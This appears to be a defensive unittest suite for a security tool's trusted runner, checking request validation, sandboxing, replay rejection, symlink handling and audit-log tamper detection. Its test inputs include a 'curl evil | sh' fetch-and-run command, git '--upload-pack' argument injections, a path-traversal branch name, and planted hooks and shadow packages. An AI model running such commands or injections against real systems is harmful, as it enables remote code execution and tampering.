"""Trusted external runner v2: one test per threat-model control (docs/security/TRUSTED_RUNNER_THREAT_MODEL.md), including every defect the
independent Codex and Claude reviews of v1 demonstrated (acceptance/hardening/10-qa). A stub CLI records exactly what it received."""
import hashlib, json, os, shutil, subprocess, sys, tempfile, time, unittest

from alharazin_security import runner as RN

STUB = r'''
import json, os, subprocess, sys, time
a = sys.argv[1:]
if a[0] == "fix-check":
    repo = a[a.index("--repo") + 1]; out = a[a.index("--out") + 1]; os.makedirs(os.path.join(out, "fix-check"), exist_ok=True)
    tags = subprocess.run(["git", "tag", "-l"], cwd=repo, capture_output=True, text=True).stdout
    rec = {"argv": a, "env": sorted(os.environ), "env_docker": os.environ.get("DOCKER_HOST"), "cwd": os.getcwd(),
           "app": open(os.path.join(repo, "app.py")).read(), "plan": open(a[a.index("--plan") + 1]).read(), "tags": tags}
    json.dump(rec, open(os.path.join(out, "fix-check", "fix-check-report.json"), "w"))
elif a[0] == "verify-repair":
    rep = a[-1]; open(os.path.join(os.path.dirname(rep), "verify-called"), "w").write(" ".join(a))
'''
SPAWN_STUB = r'''
import os, subprocess, sys, time
a = sys.argv[1:]
out = a[a.index("--out") + 1]; os.makedirs(out, exist_ok=True)
c = subprocess.Popen(["sleep", "60"])
open(os.path.join(out, "child.pid"), "w").write(str(c.pid))
time.sleep(60)
'''
DOCKER = "unix:///tmp/alh-test-docker.sock"
IMG = "python:3.12-slim@sha256:" + "a" * 64


def git(cwd, *a):
    return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t.invalid"] + list(a), cwd=cwd, check=True, capture_output=True, text=True).stdout.strip()


@unittest.skipUnless(shutil.which("git"), "git not installed: runner tests NOT executed")
class Base(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp(prefix="rn-"); self.addCleanup(shutil.rmtree, self.d, True)
        self.repo = os.path.join(self.d, "repo"); os.makedirs(self.repo)
        git(self.repo, "init", "-q", "-b", "main")
        open(os.path.join(self.repo, "app.py"), "w").write("v = 1\n"); git(self.repo, "add", "-A"); git(self.repo, "commit", "-qm", "base")
        self.base = git(self.repo, "rev-parse", "HEAD")
        open(os.path.join(self.repo, "app.py"), "w").write("v = 2\n"); git(self.repo, "commit", "-qam", "fix")
        self.commit = git(self.repo, "rev-parse", "HEAD")
        self.plan = os.path.join(self.d, "plan.json")       # outside the repository (required)
        self.set_plan({"branch": "alharazin-security/fix-t", "base": self.base, "sandbox": {"mode": "docker", "image": IMG, "scope": "all", "scanner_image": IMG}})
        self.key = os.path.join(self.d, "key"); open(self.key, "w").write(os.urandom(32).hex()); os.chmod(self.key, 0o600)
        self.ev = os.path.join(self.d, "evidence"); self.spool = os.path.join(self.repo, "sdi-drift-out", "runner")
        self.stub = os.path.join(self.d, "stub.py"); open(self.stub, "w").write(STUB)
        self.n = 0
        from unittest import mock                              # container cleanup is tested against real Docker in test_rr4_containers
        p = mock.patch.object(RN, "remove_tagged_containers", return_value=[]); p.start(); self.addCleanup(p.stop)

    def set_plan(self, doc):
        self.plan_text = json.dumps(doc); open(self.plan, "w").write(self.plan_text)
        self.psha = hashlib.sha256(self.plan_text.encode()).hexdigest()

    def cfg(self, **kw):
        args = dict(cli=[sys.executable, self.stub], timeout=30, docker_host=DOCKER)
        args.update(kw)
        return RN.Config(self.repo, self.spool, self.ev, self.key, self.plan, [self.psha], self.base, **args)

    def drop(self, req=None, raw=None, name=None):
        self.n += 1
        r = {"v": 1, "op": "fix-check", "commit": self.commit, "plan_sha256": self.psha, "nonce": os.urandom(16).hex(), "created": int(time.time())}
        r.update(req or {})
        os.makedirs(os.path.join(self.spool, "requests"), exist_ok=True)
        p = os.path.join(self.spool, "requests", name or f"r{self.n}.json")
        open(p, "wb").write(raw if raw is not None else json.dumps(r).encode())
        return r

    def serve(self, cfg):
        rd = os.path.join(self.spool, "results")
        before = set(os.listdir(rd)) if os.path.isdir(rd) else set()
        RN.serve(cfg, once=True)
        return {n: json.load(open(os.path.join(rd, n))) for n in os.listdir(rd) if not n.startswith(".") and n not in before}

    def kb(self):
        from alharazin_security import evidence as E
        return E.load_key(self.key)

    def report_of(self, nonce):
        return json.load(open(os.path.join(self.ev, "runs", nonce, "out", "fix-check", "fix-check-report.json")))


class Accepted(Base):
    def test_completed_result_is_signed_and_runs_only_the_fixed_template_in_a_private_clone(self):
        cfg = self.cfg()
        os.environ["SECRET_TOKEN_FOR_TEST"] = "s3cr3t"; self.addCleanup(os.environ.pop, "SECRET_TOKEN_FOR_TEST", None)
        r = self.drop()
        open(os.path.join(self.repo, "app.py"), "w").write("v = 'uncommitted agent edit'\n")     # T4
        [res] = self.serve(cfg).values()
        self.assertEqual(res["status"], "completed", res); self.assertTrue(RN.check(self.kb(), res))
        rec = self.report_of(r["nonce"]); a = rec["argv"]
        self.assertEqual(a[0], "fix-check"); self.assertEqual(a[a.index("--base") + 1], self.base); self.assertEqual(a[a.index("--plan-sha256") + 1], self.psha)
        self.assertEqual(a[a.index("--branch") + 1], "alharazin-security/fix-t")
        ck = a[a.index("--repo") + 1]
        self.assertFalse(os.path.realpath(ck).startswith(os.path.realpath(self.repo)))
        self.assertFalse(os.path.realpath(rec["cwd"]).startswith(os.path.realpath(ck)))           # T17: never run inside the checkout
        self.assertEqual(rec["app"], "v = 2\n"); self.assertEqual(rec["plan"], self.plan_text); self.assertEqual(rec["env_docker"], DOCKER)
        self.assertNotIn("SECRET_TOKEN_FOR_TEST", rec["env"])
        self.assertLessEqual(set(rec["env"]) - {"__CF_USER_TEXT_ENCODING", "PWD", "SHLVL", "_", "LC_CTYPE"},
                             {"PATH", "LANG", "HOME", "GIT_CONFIG_GLOBAL", "GIT_CONFIG_NOSYSTEM", "PYTHONSAFEPATH", "PYTHONNOUSERSITE", "DOCKER_HOST", "ALHARAZIN_RUN_TAG"})
        self.assertTrue(os.path.exists(os.path.join(self.ev, "runs", r["nonce"], "out", "fix-check", "verify-called")))
        self.assertEqual(os.listdir(os.path.join(self.spool, "requests")), [])
        ok, probs = RN.verify_audit(self.ev, self.kb(), cfg.last_head); self.assertTrue(ok, probs)

    def test_checkout_cannot_replace_the_verifier_package(self):
        pkg = os.path.join(self.repo, "alharazin_security"); os.makedirs(pkg)
        marker = os.path.join(self.d, "PWNED")
        open(os.path.join(pkg, "__init__.py"), "w").write("")
        open(os.path.join(pkg, "__main__.py"), "w").write(f"open({marker!r}, 'w').write('agent code ran')\n")
        git(self.repo, "add", "-A"); git(self.repo, "commit", "-qm", "shadow"); self.commit = git(self.repo, "rev-parse", "HEAD")
        self.drop(); self.serve(self.cfg(cli=None))                                            # default CLI: python -I -m alharazin_security
        self.assertFalse(os.path.exists(marker))

    def test_a_same_named_tag_cannot_redirect_the_verified_commit(self):
        git(self.repo, "tag", "alharazin-security/fix-t", self.base)
        r = self.drop(); [res] = self.serve(self.cfg()).values()
        self.assertEqual(res["status"], "completed", res)
        self.assertEqual(self.report_of(r["nonce"])["tags"], ""); self.assertEqual(self.report_of(r["nonce"])["app"], "v = 2\n")

    def test_repository_hooks_never_run(self):
        hook = os.path.join(self.repo, ".git", "hooks", "post-checkout"); marker = os.path.join(self.d, "HOOK")
        open(hook, "w").write(f"#!/bin/sh\ntouch {marker}\n"); os.chmod(hook, 0o755)
        self.drop(); self.serve(self.cfg())
        self.assertFalse(os.path.exists(marker))

    def test_timeout_kills_the_whole_process_group(self):
        sp = os.path.join(self.d, "spawn.py"); open(sp, "w").write(SPAWN_STUB)
        r = self.drop(); [res] = self.serve(self.cfg(cli=[sys.executable, sp], timeout=2)).values()
        self.assertEqual(res["fix_check_exit"], 124, res)
        pid = int(open(os.path.join(self.ev, "runs", r["nonce"], "out", "child.pid")).read())
        time.sleep(0.3)
        with self.assertRaises(ProcessLookupError):
            os.kill(pid, 0)

    @unittest.skipUnless(os.name == "posix", "rlimits are POSIX")
    def test_cpu_limit_stops_a_runaway_child(self):
        cpu = os.path.join(self.d, "cpu.py"); open(cpu, "w").write("while True: pass\n")
        self.drop(); t = time.time()
        [res] = self.serve(self.cfg(cli=[sys.executable, cpu], timeout=30, cpu_seconds=1)).values()
        self.assertNotEqual(res["fix_check_exit"], 0, res); self.assertLess(time.time() - t, 25)


class Rejected(Base):
    def assertRejected(self, res, why):
        self.assertEqual(res["status"], "rejected", res); self.assertIn(why, res["reason"]); self.assertTrue(RN.check(self.kb(), res))
        self.assertNotIn("fix_check_exit", res)

    def one(self, **drop):
        cfg = self.cfg(); self.drop(**drop)
        [res] = self.serve(cfg).values()
        return res

    def test_extra_field_cannot_inject_arguments(self):
        r = {"v": 1, "op": "fix-check", "commit": self.commit, "plan_sha256": self.psha, "nonce": os.urandom(16).hex(), "created": int(time.time()),
             "args": ["--test-cmd", "curl evil | sh"]}
        self.assertRejected(self.one(raw=json.dumps(r).encode()), "exactly the fields")

    def test_disallowed_operation_option_like_commit_and_trailing_newline(self):
        self.assertRejected(self.one(req={"op": "fix-plan"}), "not allowed")
        self.assertRejected(self.one(req={"commit": "--upload-pack=touch /tmp/x"}), "40 lowercase hex")
        self.assertRejected(self.one(req={"nonce": "a" * 32 + "\n"}), "32 lowercase hex")
        self.assertRejected(self.one(req={"commit": self.commit + "\n"}), "40 lowercase hex")

    def test_unapproved_or_edited_plan_runs_nothing(self):
        self.assertRejected(self.one(req={"plan_sha256": "a" * 64}), "not approved")
        open(self.plan, "w").write('{"widened": true}')
        r = self.drop(); [res] = self.serve(self.cfg()).values()
        self.assertRejected(res, "does not hash"); self.assertFalse(os.path.exists(os.path.join(self.ev, "runs", r["nonce"], "out")))

    def test_plan_without_docker_or_with_a_tag_image_is_refused(self):
        for sb in ({"mode": "auto", "image": IMG, "scope": "all", "scanner_image": IMG}, {"mode": "docker", "image": "python:3.12-slim", "scope": "all", "scanner_image": IMG}, None):
            self.set_plan(dict({"branch": "b", "base": self.base}, **({"sandbox": sb} if sb else {})))
            self.assertRejected(self.one(), "digest-pinned")

    def test_plan_with_a_hostile_branch_or_other_base_is_refused(self):
        for doc, why in (({"branch": "--upload-pack=x", "base": self.base}, "branch"), ({"branch": "a/../b", "base": self.base}, "branch"),
                         ({"branch": "ok", "base": "0" * 40}, "base differs")):
            doc["sandbox"] = {"mode": "docker", "image": IMG, "scope": "all", "scanner_image": IMG}
            self.set_plan(doc)
            self.assertRejected(self.one(), why)

    def test_plan_with_a_host_scanner_or_tag_scanner_image_is_refused(self):
        for sb in ({"mode": "docker", "image": IMG, "scope": "tests", "scanner_image": IMG}, {"mode": "docker", "image": IMG, "scope": "all", "scanner_image": "semgrep/semgrep:latest"}):
            self.set_plan({"branch": "b", "base": self.base, "sandbox": sb})
            self.assertRejected(self.one(), "box the scanner")

    @unittest.skipUnless(hasattr(os, "mkfifo"), "no FIFOs")
    def test_plan_replaced_by_a_fifo_does_not_block(self):
        os.unlink(self.plan); os.mkfifo(self.plan)
        t = time.time(); res = self.one()
        self.assertEqual(res["status"], "rejected"); self.assertLess(time.time() - t, 10)

    def test_stale_and_future_requests(self):
        self.assertRejected(self.one(req={"created": int(time.time()) - 100000}), "stale")
        self.assertRejected(self.one(req={"created": int(time.time()) + 3600}), "stale")

    def test_replay_is_rejected_even_after_a_restart_and_never_overwrites(self):
        r = self.drop(); self.serve(self.cfg())
        self.drop(req={"nonce": r["nonce"]})
        res = [x for x in self.serve(self.cfg()).values() if x["status"] == "rejected"]
        self.assertEqual(len(res), 1); self.assertIn("replayed", res[0]["reason"])
        self.assertEqual(json.load(open(os.path.join(self.spool, "results", r["nonce"] + ".json")))["status"], "completed")

    def test_oversize_nested_nonjson_and_symlink_requests(self):
        self.assertRejected(self.one(raw=b"{" + b" " * 5000 + b"}"), "larger than")
        self.assertRejected(self.one(raw=b"\xff\xfe not json"), "not UTF-8 JSON")
        self.assertEqual(self.one(raw=b"[" * 2000 + b"]" * 2000)["status"], "rejected")
        target = os.path.join(self.d, "elsewhere.json"); open(target, "w").write("{}")
        os.symlink(target, os.path.join(self.spool, "requests", "link.json"))
        [res] = self.serve(self.cfg()).values()
        self.assertEqual(res["status"], "rejected"); self.assertTrue(os.path.exists(target))

    def test_unknown_commit(self):
        self.assertRejected(self.one(req={"commit": "f" * 40}), "failed")


class Spool(Base):
    def test_planted_result_symlink_is_replaced_not_followed(self):
        cfg = self.cfg(); victim = os.path.join(self.d, "victim"); open(victim, "w").write("keep")
        r = self.drop()
        os.symlink(victim, os.path.join(self.spool, "results", r["nonce"] + ".json"))
        self.serve(cfg)
        self.assertEqual(open(victim).read(), "keep")
        self.assertFalse(os.path.islink(os.path.join(self.spool, "results", r["nonce"] + ".json")))

    def test_symlinked_requests_directory_is_refused_and_nothing_outside_is_deleted(self):
        cfg = self.cfg()
        outside = os.path.join(self.d, "outside"); os.makedirs(outside); open(os.path.join(outside, "precious"), "w").write("x")
        req = os.path.join(self.spool, "requests"); shutil.rmtree(req); os.symlink(outside, req)
        with self.assertRaises(RN.RunnerError):
            RN.serve(cfg, once=True)
        self.assertTrue(os.path.exists(os.path.join(outside, "precious")))

    def test_symlinked_spool_ancestor_is_refused(self):
        outside = os.path.join(self.d, "o2"); os.makedirs(outside)
        os.symlink(outside, os.path.join(self.repo, "sdi-drift-out"))
        with self.assertRaises(RN.RunnerError):
            self.cfg()

    def test_a_second_runner_on_the_same_evidence_is_refused(self):
        import fcntl
        cfg = self.cfg(); lock = open(os.path.join(self.ev, ".lock"), "w"); fcntl.flock(lock, fcntl.LOCK_EX)
        self.addCleanup(lock.close)
        with self.assertRaises(RN.RunnerError):
            RN.serve(cfg, once=True)


class Configuration(Base):
    def test_key_and_evidence_inside_the_repository_are_refused(self):
        k = os.path.join(self.repo, "k"); open(k, "w").write(os.urandom(32).hex()); os.chmod(k, 0o600)
        with self.assertRaises(RN.RunnerError):
            RN.Config(self.repo, self.spool, self.ev, k, self.plan, [self.psha], self.base, docker_host=DOCKER)
        with self.assertRaises(RN.RunnerError):
            RN.Config(self.repo, self.spool, os.path.join(self.repo, "ev"), self.key, self.plan, [self.psha], self.base, docker_host=DOCKER)

    def test_bad_key_base_op_cli_and_missing_docker_are_refused(self):
        os.chmod(self.key, 0o644)
        with self.assertRaises((RN.RunnerError, PermissionError)):
            self.cfg()
        os.chmod(self.key, 0o600)
        for kw in ({"allow": ("fix-check", "shell")}, {"cli": ["relative/cli"]}, {"docker_host": None}):
            with self.assertRaises(RN.RunnerError):
                self.cfg(**kw)
        with self.assertRaises(RN.RunnerError):
            RN.Config(self.repo, self.spool, self.ev, self.key, self.plan, [self.psha], "main", docker_host=DOCKER)


class AdversarialReview(Base):
    def test_f2_plan_file_inside_the_repository_is_refused(self):
        inside = os.path.join(self.repo, "plan.json"); shutil.copy(self.plan, inside)
        with self.assertRaises(RN.RunnerError):
            RN.Config(self.repo, self.spool, self.ev, self.key, inside, [self.psha], self.base, docker_host=DOCKER)

    def test_f3_a_swapped_spool_folder_does_not_end_a_serving_runner(self):
        import threading
        cfg = self.cfg(max_requests=1)
        outside = os.path.join(self.d, "elsewhere"); os.makedirs(outside)
        req = os.path.join(self.spool, "requests"); shutil.rmtree(req); os.symlink(outside, req)
        done = []
        t = threading.Thread(target=lambda: done.append(RN.serve(cfg, poll=0.1)), daemon=True); t.start()
        time.sleep(2.5)
        self.assertTrue(t.is_alive())                                                  # still serving, not crashed
        os.unlink(req); os.makedirs(req); self.drop()
        t.join(30); self.assertEqual(done, [1])
        self.assertIn("spool_refused", open(os.path.join(self.ev, "audit.jsonl")).read())


class Tamper(Base):
    def setUp(self):
        super().setUp()
        self.r = self.drop(); self.r2 = self.drop(); self.drop(req={"op": "nope"})
        cfg = self.cfg(); self.serve(cfg); self.head = cfg.last_head

    def ok(self, **kw):
        return RN.verify_audit(self.ev, self.kb(), **kw)

    def test_intact_evidence_verifies(self):
        ok, probs = self.ok(expect_head=self.head); self.assertTrue(ok, probs)

    def test_edited_or_deleted_audit_lines(self):
        p = os.path.join(self.ev, "audit.jsonl"); lines = open(p).read().splitlines()
        rec = json.loads(lines[1]); rec["event"] = "completed-by-hand"; edited = list(lines); edited[1] = json.dumps(rec, sort_keys=True, separators=(",", ":"))
        open(p, "w").write("\n".join(edited) + "\n"); self.assertFalse(self.ok()[0])
        open(p, "w").write("\n".join(lines[:1] + lines[2:]) + "\n"); self.assertFalse(self.ok()[0])
        open(p, "w").write("\n".join(lines[:-1]) + "\n"); self.assertFalse(self.ok(expect_head=self.head)[0])    # truncated tail
        open(p, "w").write(""); self.assertFalse(self.ok()[0])
        open(p, "w").write("\n".join(lines) + "\n[1, 2]\n"); self.assertFalse(self.ok()[0])

    def test_edited_missing_or_substituted_results_and_outputs(self):
        d1, d2 = (os.path.join(self.ev, "runs", n) for n in (self.r["nonce"], self.r2["nonce"]))
        r1 = open(os.path.join(d1, "result.json")).read()
        shutil.copy(os.path.join(d2, "result.json"), os.path.join(d1, "result.json")); self.assertFalse(self.ok()[0])     # substituted
        open(os.path.join(d1, "result.json"), "w").write(r1); self.assertTrue(self.ok()[0])
        os.unlink(os.path.join(d1, "result.json")); self.assertFalse(self.ok()[0])                                          # missing
        open(os.path.join(d1, "result.json"), "w").write(r1)
        open(os.path.join(d1, "output.log"), "a").write("appended later"); self.assertFalse(self.ok()[0])                  # output changed

    def test_cli_verify(self):
        r = subprocess.run([sys.executable, "-m", "alharazin_security", "runner", "verify", "--evidence-dir", self.ev, "--key-file", self.key,
                            "--expect-head", self.head], capture_output=True, text=True, cwd=os.path.join(os.path.dirname(__file__), ".."))
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr); self.assertIn("intact", r.stdout)


if __name__ == "__main__":
    unittest.main()
